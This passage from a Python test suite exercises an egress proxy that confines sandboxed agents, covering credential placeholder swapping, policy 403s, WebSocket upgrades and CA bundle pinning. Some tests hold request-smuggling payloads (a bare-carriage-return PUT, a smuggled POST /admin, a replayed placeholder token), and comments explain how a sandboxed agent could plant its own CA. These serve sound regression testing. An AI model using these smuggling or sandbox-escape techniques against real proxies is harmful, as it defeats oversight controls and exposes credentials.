        )
        (h1, b1, _), (h2_resp, b2, _) = results
        assert h1[":status"] == "403"
        assert b"denied by policy" in b1
        assert h2_resp[":status"] == "403"
        assert b"denied by policy" in b2
    finally:
        await proxy.stop()


@pytest.mark.asyncio
async def test_connect_rewrites_and_guards_credentials_over_http2(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    cert_path, key_path, bundle_path = ca_paths
    host = "credential.example.com"
    other_host = "other.example.com"
    received_auth: list[str] = []

    async def _upstream(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        srv = h2.connection.H2Connection(
            config=h2.config.H2Configuration(client_side=False, header_encoding="utf-8")
        )
        srv.initiate_connection()
        writer.write(srv.data_to_send())
        await writer.drain()
        while True:
            data = await reader.read(65536)
            if not data:
                break
            for event in srv.receive_data(data):
                if isinstance(event, h2.events.RequestReceived):
                    hdrs = dict(event.headers)
                    received_auth.append(hdrs.get("authorization", ""))
                    srv.send_headers(event.stream_id, [(":status", "200")], end_stream=False)
                    srv.send_data(event.stream_id, b"authed", end_stream=True)
            out = srv.data_to_send()
            if out:
                writer.write(out)
                await writer.drain()
            if received_auth:
                break
        writer.close()

    upstream_ctx = HostCertCache(cert_path, key_path).get_ssl_context(host)
    upstream_ctx.set_alpn_protocols(["h2"])
    upstream = await asyncio.start_server(_upstream, "127.0.0.1", 0, ssl=upstream_ctx)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules([f"* {host}/**", f"* {other_host}/**"]),
        cert_path,
        key_path,
        upstream_ca_bundle=bundle_path,
        block_private_destinations=False,
        credential_rewrites=[
            CredentialRewriteRule(
                host=host,
                scheme="bearer",
                synthetic=f"{SYNTHETIC_CREDENTIAL_PREFIX}test",
                real_secret="real-secret",
            )
        ],
    )
    proxy_port = await proxy.start_tcp()
    monkeypatch.setattr(asyncio.get_running_loop(), "getaddrinfo", _resolve_to_loopback())

    try:
        # Allowed bound host (with mixed-case CONNECT target) swaps placeholder over HTTP/2.
        headers, body, _ = await asyncio.wait_for(
            asyncio.to_thread(
                _h2_client_exchange,
                proxy_port,
                f"Credential.Example.Com:{upstream_port}",
                host,
                bundle_path,
                [
                    (":method", "GET"),
                    (":scheme", "https"),
                    (":authority", f"Credential.Example.Com:{upstream_port}"),
                    (":path", "/ok"),
                    ("authorization", f"Bearer {SYNTHETIC_CREDENTIAL_PREFIX}test"),
                ],
            ),
            timeout=15,
        )
        assert headers[":status"] == "200"
        assert body == b"authed"
        assert received_auth == ["Bearer real-secret"]

        # Replaying the placeholder to another host over HTTP/2 is rejected with 403.
        headers2, _body2, _ = await asyncio.wait_for(
            asyncio.to_thread(
                _h2_client_exchange,
                proxy_port,
                f"{other_host}:{upstream_port}",
                other_host,
                bundle_path,
                [
                    (":method", "GET"),
                    (":scheme", "https"),
                    (":authority", f"{other_host}:{upstream_port}"),
                    (":path", "/leak"),
                    ("authorization", f"Bearer {SYNTHETIC_CREDENTIAL_PREFIX}test"),
                ],
            ),
            timeout=15,
        )
        assert headers2[":status"] == "403"
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()


@pytest.mark.asyncio
@pytest.mark.parametrize("model_relay", [False, True])
async def test_connect_blocks_http2_when_relay_requires_http1(
    ca_paths: tuple[Path, Path, Path], monkeypatch: pytest.MonkeyPatch, model_relay: bool
) -> None:
    from omnigent.inner.claude_model_access import ClaudeModelAccess

    cert_path, key_path, bundle_path = ca_paths
    host = "model.example.com"
    rules = parse_rules([f"* {host}/**"])
    if model_relay:
        proxy = ClaudeModelAccess(f"https://{host}", "x-api-key", lambda: "secret").create_proxy(
            rules,
            cert_path,
            key_path,
            upstream_ca_bundle=bundle_path,
            block_private_destinations=False,
        )
    else:
        proxy = EgressProxy(
            rules,
            cert_path,
            key_path,
            block_private_destinations=False,
            request_body_transform=lambda *args: args[-1],
        )
    forward = AsyncMock()
    monkeypatch.setattr(proxy, "_forward_http2", forward)
    proxy_port = await proxy.start_tcp()
    try:
        # A malicious client can send the preface without negotiating HTTP/2.
        observed = await asyncio.wait_for(
            asyncio.to_thread(
                _mitm_client_send_inner,
                proxy_port,
                f"{host}:443",
                host,
                bundle_path,
                b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n",
            ),
            timeout=15,
        )
        assert b"403 Forbidden" in observed
        forward.assert_not_awaited()
    finally:
        await proxy.stop()


@pytest.mark.asyncio
@pytest.mark.parametrize("model_host", [False, True], ids=["ordinary-host", "model-host"])
@pytest.mark.parametrize(
    "request_line,extra_headers,forwarded_headers",
    [
        pytest.param(
            b"POST /v1/messages HTTP/1.1\r\n",
            b"X-Tag: first\r\nX-Tag: second\r\n",
            b"X-Tag: first\r\nX-Tag: second\r\n",
            id="repeated-header",
        ),
        pytest.param(
            b"POST /v1/messages HTTP/1.1\r\n",
            b"X-Label: caf\xe9\r\n",
            b"X-Label: =?unknown-8bit?q?caf=E9?=\r\n",
            id="non-ascii-header",
        ),
        pytest.param(
            b"POST /v1/messages HTTP/1.1\r\n",
            b"Expect: 100-continue\r\n",
            b"Expect: 100-continue\r\n",
            id="expect-with-eager-body",
        ),
        pytest.param(
            b"POST   /v1/messages   HTTP/1.0\r\n",
            b"",
            None,
            id="noncanonical-request-line",
        ),
    ],
)
async def test_claude_relay_scopes_strict_connect_parsing_to_model_host(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
    model_host: bool,
    request_line: bytes,
    extra_headers: bytes,
    forwarded_headers: bytes | None,
) -> None:
    """Ordinary HTTPS remains compatible while signed framing stays strict."""
    from omnigent.inner.claude_model_access import ClaudeModelAccess

    cert_path, key_path, bundle_path = ca_paths
    host = "model.example.com" if model_host else "ordinary.example.com"
    body = b'{"model":"claude-test","messages":[]}'
    received: list[tuple[bytes, bytes]] = []

    async def upstream_request(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        try:
            headers = await reader.readuntil(b"\r\n\r\n")
            received.append((headers, await reader.readexactly(len(body))))
            writer.write(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok")
            await writer.drain()
        finally:
            writer.close()
            await writer.wait_closed()

    upstream = await asyncio.start_server(
        upstream_request,
        "127.0.0.1",
        0,
        ssl=HostCertCache(cert_path, key_path).get_ssl_context(host),
    )
    upstream_port = upstream.sockets[0].getsockname()[1]
    access = ClaudeModelAccess("https://model.example.com", "x-api-key", lambda: "parent-secret")
    proxy = access.create_proxy(
        parse_rules(["POST ordinary.example.com/v1/messages"]),
        cert_path,
        key_path,
        upstream_ca_bundle=bundle_path,
        block_private_destinations=False,
    )
    forward = AsyncMock(wraps=proxy._forward_https)
    monkeypatch.setattr(proxy, "_forward_https", forward)
    credential = AsyncMock(side_effect=AssertionError("request must not resolve credentials"))
    monkeypatch.setattr(proxy._credential_source, "token_for_request", credential)
    proxy_port = await proxy.start_tcp()
    monkeypatch.setattr(asyncio.get_running_loop(), "getaddrinfo", _resolve_to_loopback())
    request = (
        request_line
        + (
            f"Host: {host}\r\nContent-Type: application/json\r\nContent-Length: {len(body)}\r\n"
        ).encode()
        + (f"Authorization: Bearer {access.placeholder}\r\n".encode() if model_host else b"")
        + extra_headers
        + b"\r\n"
        + body
    )
    try:
        # Expect is sent with the body immediately; no 100-continue handshake is tested.
        response = await asyncio.wait_for(
            asyncio.to_thread(
                _mitm_client_send_inner,
                proxy_port,
                f"{host.upper()}:{443 if model_host else upstream_port}",
                host,
                bundle_path,
                request,
            ),
            timeout=15,
        )
        if model_host:
            assert b"403 Forbidden" in response
            forward.assert_not_awaited()
            assert received == []
        else:
            assert response.startswith(b"HTTP/1.1 200 OK\r\n"), response
            forward.assert_awaited_once()
            assert len(received) == 1
            headers, received_body = received[0]
            assert headers.startswith(b"POST /v1/messages HTTP/1.1\r\n")
            if forwarded_headers is not None:
                assert forwarded_headers in headers
            assert received_body == body
            assert b"Authorization:" not in headers
            assert b"parent-secret" not in headers
        credential.assert_not_awaited()
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()


def test_tunnel_parser_defaults_preserve_frozen_signer_framing(
    ca_paths: tuple[Path, Path, Path],
) -> None:
    """Signers without a host override retain their frozen route and strict headers."""
    from omnigent.inner.model_egress import FrozenModelRoute
    from omnigent.inner.model_signer_service import _SignerRelay
    from omnigent.inner.model_signing import SigningRejected

    cert_path, key_path, bundle_path = ca_paths
    host = "model.example.com"
    proxy = _SignerRelay(
        route=FrozenModelRoute("POST", host, "/v1/responses"),
        placeholder="session-placeholder",
        bearer_token="parent-secret",
        ca_cert_path=cert_path,
        ca_key_path=key_path,
        ca_bundle_path=bundle_path,
        provider_port=None,
    )
    assert proxy._parse_tunnel_request_line(host, b"POST /v1/responses HTTP/1.1\r\n") == (
        "POST",
        "/v1/responses",
    )
    assert proxy._parse_tunnel_content_length(host, b"Content-Length: 0\r\n\r\n") == 0
    with pytest.raises(SigningRejected):
        proxy._parse_tunnel_request_line(host, b"POST /other-route HTTP/1.1\r\n")
    with pytest.raises(SigningRejected):
        proxy._parse_tunnel_content_length(
            host, b"Content-Length: 0\r\nX-Tag: first\r\nX-Tag: second\r\n\r\n"
        )
    with pytest.raises(SigningRejected):
        proxy._parse_tunnel_content_length(
            host, b"Content-Length: 0\r\nTransfer-Encoding: chunked\r\n\r\n"
        )


@pytest.mark.asyncio
async def test_s6_connect_rejects_control_byte_in_inner_request_line(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A bare ``\\r`` in the inner request line is rejected with 403 and
    is NEVER forwarded upstream (request-smuggling proof-of-concept).

    Without the fix the proxy parsed ``GET /repos/myorg/allowed`` (the
    policy-allowed view) but forwarded the raw bytes
    ``GET /repos/myorg/allowed\\rPUT\\r/repos/OTHERORG/secret HTTP/1.1``
    verbatim, smuggling a ``PUT`` to a path the rule never authorized.
    """
    cert_path, key_path, bundle_path = ca_paths
    host = "allowed.example.com"

    # Recording TLS upstream — if the proxy ever forwarded the smuggled
    # request, the request line would land here. We assert it does not.
    received: list[bytes] = []

    async def _upstream(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        line = await reader.readline()
        received.append(line)
        writer.write(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok")
        with contextlib.suppress(Exception):
            await writer.drain()
        writer.close()

    upstream_ctx = HostCertCache(cert_path, key_path).get_ssl_context(host)
    upstream = await asyncio.start_server(_upstream, "127.0.0.1", 0, ssl=upstream_ctx)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules([f"GET {host}/repos/myorg/**"]),
        cert_path,
        key_path,
        upstream_ca_bundle=bundle_path,
        # The upstream listens on loopback; skip the private-destination
        # block so we exercise the request-line path, not the dest check.
        block_private_destinations=False,
    )
    proxy_port = await proxy.start_tcp()

    loop = asyncio.get_event_loop()
    monkeypatch.setattr(loop, "getaddrinfo", _resolve_to_loopback())

    smuggled = (
        b"GET /repos/myorg/allowed\rPUT\r/repos/OTHERORG/secret HTTP/1.1\r\n"
        b"Host: " + host.encode() + b"\r\n\r\n"
    )

    try:
        response = await asyncio.wait_for(
            asyncio.to_thread(
                _mitm_client_send_inner,
                proxy_port,
                f"{host}:{upstream_port}",
                host,
                bundle_path,
                smuggled,
            ),
            timeout=15,
        )

        assert b"403 Forbidden" in response, (
            f"Inner request line with a bare \\r MUST be rejected with "
            f"403. Got: {response[:200]!r}"
        )
        assert received == [], (
            f"Smuggled request line MUST NOT reach the upstream — the "
            f"control byte has to be rejected before forwarding. "
            f"Upstream received: {received!r}"
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()


@pytest.mark.asyncio
async def test_s6_connect_reserializes_request_line_to_upstream(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The forwarded request line is re-serialized from the parsed
    (method, path), not echoed verbatim — so the upstream receives
    exactly what the policy authorized.

    We send a deliberately messy-but-benign request line (extra spaces,
    HTTP/1.0) and assert the upstream sees the normalized
    ``GET /repos/myorg/file HTTP/1.1`` line. This proves the proxy no
    longer forwards ``inner_first`` verbatim, closing the
    policy-vs-forwarded byte differential.
    """
    cert_path, key_path, bundle_path = ca_paths
    host = "allowed.example.com"

    received: list[bytes] = []

    async def _upstream(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        line = await reader.readline()
        received.append(line)
        writer.write(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok")
        with contextlib.suppress(Exception):
            await writer.drain()
        writer.close()

    upstream_ctx = HostCertCache(cert_path, key_path).get_ssl_context(host)
    upstream = await asyncio.start_server(_upstream, "127.0.0.1", 0, ssl=upstream_ctx)
    upstream_port = upstream.sockets[0].getsockname()[1]

    proxy = EgressProxy(
        parse_rules([f"GET {host}/repos/myorg/**"]),
        cert_path,
        key_path,
        upstream_ca_bundle=bundle_path,
        block_private_destinations=False,
    )
    proxy_port = await proxy.start_tcp()

    loop = asyncio.get_event_loop()
    monkeypatch.setattr(loop, "getaddrinfo", _resolve_to_loopback())

    messy = b"GET   /repos/myorg/file   HTTP/1.0\r\nHost: " + host.encode() + b"\r\n\r\n"

    try:
        response = await asyncio.wait_for(
            asyncio.to_thread(
                _mitm_client_send_inner,
                proxy_port,
                f"{host}:{upstream_port}",
                host,
                bundle_path,
                messy,
            ),
            timeout=15,
        )

        assert b"200 OK" in response, (
            f"Benign allowed request should be forwarded and succeed. Got: {response[:200]!r}"
        )
        assert received == [b"GET /repos/myorg/file HTTP/1.1\r\n"], (
            f"Upstream MUST receive the request line re-serialized from "
            f"the parsed (method, path), not the verbatim inner bytes. "
            f"Got: {received!r}"
        )
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()


def _mitm_client_websocket_echo(
    proxy_port: int, host: str, upstream_port: int, ca_bundle: Path, message: bytes
) -> tuple[bytes, bytes]:
    raw = socket.create_connection(("127.0.0.1", proxy_port), timeout=10)
    with contextlib.closing(raw):
        raw.sendall(f"CONNECT {host}:{upstream_port} HTTP/1.1\r\nHost: {host}\r\n\r\n".encode())
        established = b""
        while b"\r\n\r\n" not in established and (chunk := raw.recv(4096)):
            established += chunk
        context = ssl.create_default_context(cafile=str(ca_bundle))
        context.minimum_version = ssl.TLSVersion.TLSv1_2
        tls = context.wrap_socket(raw, server_hostname=host)
        with contextlib.closing(tls):
            tls.sendall(
                f"GET /v1/responses HTTP/1.1\r\nHost: {host}\r\nConnection: Upgrade\r\n"
                "Upgrade: websocket\r\nSec-WebSocket-Version: 13\r\n"
                "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n\r\n".encode()
            )
            received = b""
            while b"\r\n\r\n" not in received and (chunk := tls.recv(4096)):
                received += chunk
            head, _, frame = received.partition(b"\r\n\r\n")
            if not head.startswith(b"HTTP/1.1 101"):
                return head, b""
            mask = b"\x01\x02\x03\x04"
            masked = bytes(byte ^ mask[index % 4] for index, byte in enumerate(message))
            tls.sendall(bytes([0x81, 0x80 | len(message)]) + mask + masked)
            with contextlib.suppress(TimeoutError):
                while len(frame) < 2 + len(message) and (chunk := tls.recv(4096)):
                    frame += chunk
            return head, frame


@pytest.mark.asyncio
async def test_connect_relays_websocket_session_for_allowed_host(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    cert_path, key_path, bundle_path = ca_paths
    host = "model.example.com"

    async def _upstream(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        with contextlib.suppress(Exception):
            head = await asyncio.wait_for(reader.readuntil(b"\r\n\r\n"), timeout=10)
            headers = {
                name.strip().lower(): value.strip()
                for name, _, value in (
                    line.decode("latin-1").partition(":") for line in head.split(b"\r\n")[1:]
                )
            }
            # RFC 6455 servers refuse a handshake whose Connection header lacks "upgrade".
            if "upgrade" not in headers.get("connection", "").lower():
                writer.write(b"HTTP/1.1 426 Upgrade Required\r\nContent-Length: 0\r\n\r\n")
            else:
                writer.write(
                    b"HTTP/1.1 101 Switching Protocols\r\nUpgrade: websocket\r\n"
                    b"Connection: Upgrade\r\nSec-WebSocket-Accept: "
                    b"s3pPLMBiTxaQ9kYGzzhZRbK+xOo=\r\n\r\n"
                )
                await writer.drain()
                frame_head = await asyncio.wait_for(reader.readexactly(2), timeout=10)
                mask = await reader.readexactly(4)
                payload = await reader.readexactly(frame_head[1] & 0x7F)
                echoed = bytes(byte ^ mask[index % 4] for index, byte in enumerate(payload))
                writer.write(bytes([0x81, len(echoed)]) + echoed)
            await writer.drain()
        writer.close()

    upstream_ctx = HostCertCache(cert_path, key_path).get_ssl_context(host)
    upstream = await asyncio.start_server(_upstream, "127.0.0.1", 0, ssl=upstream_ctx)
    upstream_port = upstream.sockets[0].getsockname()[1]
    proxy = EgressProxy(
        parse_rules([f"* {host}/**"]),
        cert_path,
        key_path,
        upstream_ca_bundle=bundle_path,
        block_private_destinations=False,
    )
    proxy_port = await proxy.start_tcp()
    monkeypatch.setattr(asyncio.get_event_loop(), "getaddrinfo", _resolve_to_loopback())
    try:
        head, frame = await asyncio.wait_for(
            asyncio.to_thread(
                _mitm_client_websocket_echo, proxy_port, host, upstream_port, bundle_path, b"ping"
            ),
            timeout=30,
        )
        assert head.startswith(b"HTTP/1.1 101"), head
        assert frame == b"\x81\x04ping"
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()


@pytest.mark.parametrize(
    ("rule", "expected_status", "expected_connection"),
    [
        pytest.param("GET {host}/**", b"426", "close", id="path-without-post"),
        pytest.param("* {host}/**", b"403", "upgrade", id="upstream-refuses"),
    ],
)
@pytest.mark.asyncio
async def test_connect_never_relays_client_bytes_after_websocket_upgrade_is_not_granted(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
    rule: str,
    expected_status: bytes,
    expected_connection: str,
) -> None:
    cert_path, key_path, bundle_path = ca_paths
    host = "model.example.com"
    heads: list[bytes] = []
    trailing: list[bytes] = []

    async def _upstream(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        head = await reader.readuntil(b"\r\n\r\n")
        heads.append(head)
        status = b"403 Forbidden" if b"connection: upgrade" in head.lower() else b"426 Upgrade"
        writer.write(b"HTTP/1.1 " + status + b"\r\nContent-Length: 0\r\n\r\n")
        await writer.drain()
        with contextlib.suppress(TimeoutError):
            trailing.append(await asyncio.wait_for(reader.read(4096), timeout=0.5))
        writer.close()

    upstream_ctx = HostCertCache(cert_path, key_path).get_ssl_context(host)
    upstream = await asyncio.start_server(_upstream, "127.0.0.1", 0, ssl=upstream_ctx)
    upstream_port = upstream.sockets[0].getsockname()[1]
    proxy = EgressProxy(
        parse_rules([rule.format(host=host)]),
        cert_path,
        key_path,
        upstream_ca_bundle=bundle_path,
        block_private_destinations=False,
    )
    proxy_port = await proxy.start_tcp()
    monkeypatch.setattr(asyncio.get_event_loop(), "getaddrinfo", _resolve_to_loopback())
    handshake = (
        f"GET /v1/responses HTTP/1.1\r\nHost: {host}\r\nConnection: Upgrade\r\n"
        "Upgrade: websocket\r\nSec-WebSocket-Version: 13\r\n"
        "Sec-WebSocket-Key: dGhlIHNhbXBsZSBub25jZQ==\r\n\r\n"
    ).encode()
    smuggled = f"POST /admin HTTP/1.1\r\nHost: {host}\r\nContent-Length: 0\r\n\r\n".encode()
    try:
        response = await asyncio.wait_for(
            asyncio.to_thread(
                _mitm_client_send_inner,
                proxy_port,
                f"{host}:{upstream_port}",
                host,
                bundle_path,
                handshake + smuggled,
            ),
            timeout=30,
        )
        assert response.split(b" ", 2)[1] == expected_status, response
        assert len(heads) == 1
        assert f"connection: {expected_connection}\r\n".encode() in heads[0].lower()
        assert trailing in ([], [b""])
    finally:
        await proxy.stop()
        upstream.close()
        await upstream.wait_closed()


# ---------------------------------------------------------------------------
# Upstream trust anchor pinned at construction, not re-read per request
#
# The proxy's upstream TLS verification context MUST be built once in
# ``__init__`` from the configured CA bundle and reused for every
# request. The vulnerable implementation called
# ``ssl.create_default_context(cafile=str(self._upstream_ca_bundle))``
# inside ``_forward_https`` on EVERY request. Because the controller
# handed it a copy of the bundle living in the sandbox-writable scratch
# tmpdir, a sandboxed agent could append its own CA (so the parent
# trusts attacker-issued certs for allow-listed upstreams) or truncate
# the file (self-DoS) and the change would take effect on the next
# forward. The fix sources the context from the host-only bundle and
# pins it at construction.
# ---------------------------------------------------------------------------


@dataclass
class _TunnelProbeOutcome:
    """Result of a single HTTPS-over-CONNECT request through the proxy.

    Captures either the inner HTTP status the proxy returned over the
    established TLS tunnel, or the client-side exception that ended the
    request before any status arrived (a torn tunnel).

    :param status: The inner HTTP status code the proxy returned over
        the MITM tunnel, e.g. ``502``. ``None`` when the tunnel was
        torn before a response line was read.
    :param error: ``"<ExcType>: <msg>"`` for the client-side exception
        that ended the request, e.g.
        ``"RemoteDisconnected: Remote end closed connection ..."``.
        ``None`` on a clean response.
    """

    status: int | None
    error: str | None


def _tunnel_get_through_proxy(
    proxy_port: int, ca_bundle_pem: str, host: str
) -> _TunnelProbeOutcome:
    """Issue ``GET https://<host>/`` through the MITM proxy and report
    the inner status (or the tearing exception).

    Runs the blocking ``http.client`` tunnel client so it can be driven
    from an async test via :func:`asyncio.to_thread` without touching
    the proxy's event loop. The client trusts the MITM CA via *in-memory*
    PEM (``cadata``) rather than a file path, so the test can delete the
    proxy's configured bundle without disturbing the client's own trust.

    :param proxy_port: Loopback TCP port the :class:`EgressProxy` is
        listening on (from ``start_tcp``).
    :param ca_bundle_pem: The MITM CA bundle as PEM text, used to build
        the client's trust store so the inner TLS handshake against the
        proxy's synthesized leaf cert succeeds.
    :param host: The CONNECT target / inner ``Host`` (a DNS name so the
        MITM leaf's DNS SAN matches), e.g. ``"allowed.test"``.
    :returns: A :class:`_TunnelProbeOutcome` describing what the client
        observed.
    """
    import http.client

    ctx = ssl.create_default_context(cadata=ca_bundle_pem)
    conn = http.client.HTTPSConnection("127.0.0.1", proxy_port, context=ctx, timeout=10)
    try:
        conn.set_tunnel(host, 443)
        conn.request("GET", "/", headers={"Host": host, "Connection": "close"})
        resp = conn.getresponse()
        return _TunnelProbeOutcome(status=resp.status, error=None)
    except Exception as exc:
        # The test deliberately captures any client-side exception (e.g.
        # RemoteDisconnected from a torn tunnel) as the regression signal.
        return _TunnelProbeOutcome(status=None, error=f"{type(exc).__name__}: {exc}")
    finally:
        with contextlib.suppress(Exception):
            conn.close()


@pytest.mark.asyncio
async def test_upstream_ca_pinned_at_construction_not_reread_per_request(
    ca_paths: tuple[Path, Path, Path],
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The upstream verification context is built ONCE at construction;
    mutating/removing the configured CA bundle file afterward does NOT
    affect request handling.

    This is the regression guard for the upstream-CA-bundle re-read
    vulnerability. The probe completes a real MITM TLS tunnel to an
    allow-listed host and sends an inner GET. DNS
    for that host is stubbed to fail, so the proxy reaches the upstream
    connect and returns ``502`` — proving ``_forward_https`` ran all the
    way to the upstream open (which requires the upstream SSL context to
    have been built successfully).

    We then DELETE the bundle file the proxy was constructed with and
    repeat the request. With the fix, the proxy reuses the context it
    pinned in ``__init__`` and still returns ``502``. With the
    vulnerable code (``ssl.create_default_context(cafile=...)`` on every
    request), the now-missing file raises ``FileNotFoundError`` inside
    ``_forward_https``, the handler aborts, and the client sees a torn
    tunnel (no inner status) — so this test would fail. Deleting the
    file stands in for the agent mutating the sandbox-writable copy the
    vulnerable controller passed in: if the proxy re-reads it per
    request, the agent's change takes effect.
    """
    cert_path, key_path, bundle_path = ca_paths
    upstream_host = "allowed.test"
    proxy = EgressProxy(
        parse_rules([f"GET {upstream_host}/**"]),
        cert_path,
        key_path,
        # The configured bundle — the proxy must read this exactly once,
        # here, and never again. The test deletes it mid-flight below.
        upstream_ca_bundle=bundle_path,
        # Skip the private-destination guard so the destination check
        # doesn't resolve DNS itself (it fails closed on a DNS error).
        # We want the request to reach the upstream open_connection and
        # fail THERE, yielding a 502 we can observe over the tunnel.
        block_private_destinations=False,
    )
    port = await proxy.start_tcp()

    # Stub DNS so the upstream open_connection fails deterministically
    # (offline, no real network) and the proxy returns 502 instead of
    # dialing a real host. Loopback still resolves so the test client
    # can reach the proxy's listener.
    loop = asyncio.get_event_loop()
    real_getaddrinfo = loop.getaddrinfo

    async def _stub_getaddrinfo(host: str, port: int, **kwargs: object) -> list:
        if host in ("127.0.0.1", "localhost", "::1"):
            return await real_getaddrinfo(host, port, **kwargs)  # type: ignore[arg-type]
        raise socket.gaierror(socket.EAI_NONAME, f"stubbed NXDOMAIN for {host}")

    monkeypatch.setattr(loop, "getaddrinfo", _stub_getaddrinfo)

    # Read the MITM CA into memory once so the client's trust survives
    # the file deletion that simulates the attacker's mutation.
    ca_bundle_pem = bundle_path.read_text()

    try:
        # Baseline: with the bundle present, the proxy builds the
        # upstream context, attempts the (stubbed-to-fail) upstream
        # connect, and returns 502 over the tunnel. 502 here proves
        # _forward_https reached the upstream-open stage.
        before = await asyncio.to_thread(
            _tunnel_get_through_proxy, port, ca_bundle_pem, upstream_host
        )
        assert before.status == 502, (
            f"Baseline request did not reach the upstream-connect stage. "
            f"Expected inner status 502 (upstream DNS stubbed to fail), got "
            f"status={before.status!r} error={before.error!r}. If this isn't "
            f"502 the test setup is wrong, not the fix."
        )

        # Attacker action stand-in: the file the proxy was told to use as
        # its upstream trust anchor is mutated/removed. A pinned context
        # is immune; a per-request cafile read is not.
        bundle_path.unlink()

        after = await asyncio.to_thread(
            _tunnel_get_through_proxy, port, ca_bundle_pem, upstream_host
        )
        assert after.status == 502, (
            f"After deleting the configured CA bundle, the proxy failed to "
            f"serve the request (got status={after.status!r} error={after.error!r}). "
            f"This means _forward_https re-read the now-missing cafile per "
            f"request (FileNotFoundError tore the tunnel) instead of reusing "
            f"the context pinned in __init__ — regression: the upstream trust "
            f"anchor is sourced from a mutable, per-request file read."
        )
    finally:
        await proxy.stop()


# ---------------------------------------------------------------------------
# Credential-proxy rewrite (secretless credential_proxy) — real round trips
# through the plain-HTTP proxy path with a local capturing upstream.
# ---------------------------------------------------------------------------


@dataclass
class _CapturedRequest:
    """Selected headers captured by the local upstream.

    :param authorization: The exact ``Authorization`` header value the
        upstream received, e.g. ``"Bearer real-secret"``, or ``None``
        when the request carried no such header.
    :param connection: Every ``Connection`` header value the upstream
        received, lowercased, in order. A list (not a scalar) so a test
        can assert the proxy collapsed any client-supplied
        ``Connection`` / ``Keep-Alive`` headers into exactly one
        ``close`` rather than forwarding duplicates.
    :param max_forwards: The ``Max-Forwards`` header value the upstream
        received (as sent, e.g. ``"2"``), or ``None`` when the request
        carried no such header — lets a test assert the proxy decremented
        the hop count on a forwarded TRACE / OPTIONS.
    :param method: The request method the upstream received, e.g.
        ``"GET"`` or ``"TRACE"``, or ``None`` when the request line could
        not be parsed.
    """

    authorization: str | None
    connection: list[str] = field(default_factory=list)
    max_forwards: str | None = None
    method: str | None = None


async def _start_capturing_upstream(
    captured: list[_CapturedRequest], ssl_context: ssl.SSLContext | None = None
) -> asyncio.Server:
    """Start a loopback HTTP server that records each ``Authorization`` header.

    The server reads the request head, appends the captured authorization
    to *captured*, and always replies ``200 OK``. This is the upstream the
    proxy forwards rewritten requests to, so the captured value is exactly
    what crossed the proxy boundary toward the real service.

    :param captured: List the server appends one entry to per request.
    :returns: A running :class:`asyncio.Server` on ``127.0.0.1``.
    """

    async def _handle(reader: asyncio.StreamReader, writer: asyncio.StreamWriter) -> None:
        head = await reader.readuntil(b"\r\n\r\n")
        auth: str | None = None
        connection: list[str] = []
        max_forwards: str | None = None
        lines = head.split(b"\r\n")
        method: str | None = None
        if lines and lines[0]:
            method = lines[0].split(b" ", 1)[0].decode("latin-1")
        for line in lines:
            if line[:14].lower() == b"authorization:":
                auth = line.partition(b":")[2].strip().decode("latin-1")
            elif line[:11].lower() == b"connection:":
                connection.append(line.partition(b":")[2].strip().decode("latin-1").lower())
            elif line[:13].lower() == b"max-forwards:":
                max_forwards = line.partition(b":")[2].strip().decode("latin-1")
        captured.append(
            _CapturedRequest(
                authorization=auth,
                connection=connection,
                max_forwards=max_forwards,
                method=method,
            )
        )
        writer.write(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\nConnection: close\r\n\r\nok")
        await writer.drain()
        writer.close()

    return await asyncio.start_server(_handle, "127.0.0.1", 0, ssl=ssl_context)


async def _proxied_http_get(
    *,
    proxy_port: int,
    upstream_port: int,
    authorization: str | None,
) -> bytes:
    """Send one plain-HTTP GET through the proxy, optionally authenticated.

    :param proxy_port: Loopback TCP port the proxy listens on.
    :param upstream_port: Port of the local capturing upstream.
    :param authorization: The raw ``Authorization`` value the sandbox
        would send (carrying a synthetic placeholder), or ``None`` to
        send a bare request with no ``Authorization`` header — the
        swap-on-access client shape.
    :returns: The raw response bytes the client received from the proxy.
    """
    reader, writer = await asyncio.open_connection("127.0.0.1", proxy_port)
    auth_line = f"Authorization: {authorization}\r\n" if authorization is not None else ""
    request = (
        f"GET http://127.0.0.1:{upstream_port}/probe HTTP/1.1\r\n"
        f"Host: 127.0.0.1:{upstream_port}\r\n"
        f"{auth_line}"
        "Connection: close\r\n"
        "\r\n"
    ).encode("latin-1")
    writer.write(request)
    await writer.drain()
    response = await asyncio.wait_for(reader.read(4096), timeout=5)
    writer.close()
    with contextlib.suppress(Exception):
        await writer.wait_closed()
    return response


async def _proxied_http_request(
    *,
    proxy_port: int,
    upstream_port: int,
    method: str,
    authorization: str | None = None,
    extra_headers: str = "",
) -> bytes:
    """Send one plain-HTTP request of an arbitrary method through the proxy.

